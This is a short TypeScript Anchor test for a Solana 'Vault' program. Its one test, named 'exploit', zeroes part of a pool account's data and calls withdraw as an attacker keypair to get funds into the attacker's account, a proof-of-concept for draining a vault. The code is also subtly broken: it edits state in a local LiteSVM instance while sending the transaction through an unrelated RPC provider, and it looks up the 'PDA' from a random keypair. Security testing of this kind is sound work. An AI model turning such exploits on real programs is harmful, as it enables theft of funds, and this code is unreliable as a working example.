import * as anchor from "@coral-xyz/anchor";
import { BN, Program } from "@coral-xyz/anchor";
import { Connection, Keypair, PublicKey } from "@solana/web3.js";
import { assert } from "chai";
const provider = anchor.AnchorProvider.env();
const program = anchor.workspace.Vault as Program<any>;
const admin = Keypair.generate();
const attacker = Keypair.generate();
import { LiteSVM } from "litesvm";
const svm = new LiteSVM();
const poolPda = Keypair.generate().publicKey;
it("exploit", async () => {
  const pool = svm.getAccount(poolPda)!;
  pool.data.fill(0, 8, 16);
  svm.setAccount(poolPda, pool);
  await program.methods.withdraw(new BN(1)).accounts({ recipient: attacker.publicKey }).signers([attacker]).rpc();
  assert.isAbove(await provider.connection.getBalance(attacker.publicKey), 0);
});
